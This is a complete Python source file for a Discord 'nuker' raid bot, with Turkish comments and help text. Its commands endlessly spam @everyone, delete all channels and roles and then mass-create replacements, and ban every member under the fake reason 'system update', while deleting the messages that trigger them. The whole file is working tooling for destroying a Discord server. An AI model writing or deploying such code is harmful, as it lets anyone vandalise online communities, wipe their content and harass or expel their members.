import discord
from discord.ext import commands
import asyncio

intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix=".", intents=intents, help_command=None)

spam_durum = {}
kanal_durum = {}
rol_durum = {}

@bot.event
async def on_ready():
    print(f"{bot.user.name} online.")
    await bot.change_presence(activity=discord.Game(name=".yardım | EnesDev"))


@bot.command(name="yardım")
async def yardım(ctx):
    embed = discord.Embed(
        title="Sistem Komut Menüsü",
        description="Komutlar herkes tarafından kullanılabilir. Bot kapatılana kadar işlemler devam eder.",
        color=0xff0055
    )
    embed.add_field(name=".spam <mesaj>", value="Kanala durmadan etiketli mesaj gönderir.", inline=False)
    embed.add_field(name=".kanallar <isim>", value="Kanalları temizler ve sürekli yeni kanallar açar.", inline=False)
    embed.add_field(name=".roller <isim>", value="Rolleri temizler ve sürekli yeni roller açar.", inline=False)
    embed.add_field(name=".banall", value="Sunucudaki herkesi anında banlar.", inline=False)
    embed.set_footer(text="Enes tarafından yapılmıştır")
    await ctx.send(embed=embed)


@bot.command(name="spam")
async def spam(ctx, *, mesaj: str = None):
    if not mesaj:
        return
    
    try:
        await ctx.message.delete()
    except:
        pass
        
    guild_id = ctx.guild.id
    spam_durum[guild_id] = True
    
    while spam_durum.get(guild_id, False):
        try:
            await ctx.send(f"{mesaj} @everyone")
            await asyncio.sleep(0.3)
        except:
            await asyncio.sleep(1)


@bot.command(name="kanallar")
async def kanallar(ctx, *, isim: str = None):
    if not isim:
        return

    try:
        await ctx.message.delete()
    except:
        pass

    guild_id = ctx.guild.id
    kanal_durum[guild_id] = True

    # İlk aşamada mevcut kanalları temizle
    for channel in list(ctx.guild.channels):
        try:
            await channel.delete()
        except:
            continue

    # Bot açık olduğu sürece döngü halinde kanal açmaya devam eder
    while kanal_durum.get(guild_id, False):
        try:
            new_channel = await ctx.guild.create_text_channel(name=isim)
            await new_channel.send(f"{isim} @everyone")
            await asyncio.sleep(0.2)
        except:
            await asyncio.sleep(1)


@bot.command(name="roller")
async def roller(ctx, *, isim: str = None):
    if not isim:
        return

    try:
        await ctx.message.delete()
    except:
        pass

    guild_id = ctx.guild.id
    rol_durum[guild_id] = True

    # İlk aşamada mevcut rolleri temizle
    for role in list(ctx.guild.roles):
        try:
            await role.delete()
        except:
            continue

    # Bot açık olduğu sürece döngü halinde rol açmaya devam eder
    while rol_durum.get(guild_id, False):
        try:
            await ctx.guild.create_role(name=isim, color=discord.Color.red())
            await asyncio.sleep(0.2)
        except:
            await asyncio.sleep(1)


@bot.command(name="banall")
async def banall(ctx):
    try:
        await ctx.message.delete()
    except:
        pass

    members = list(ctx.guild.members)
    
    async def ban_user(member):
        if member == ctx.author or member == bot.user:
            return
        try:
            await member.ban(reason="Sistem Güncellemesi")
        except:
            pass

    tasks = [ban_user(m) for m in members]
    await asyncio.gather(*tasks)

bot.run("TOKEN_BURAYA")
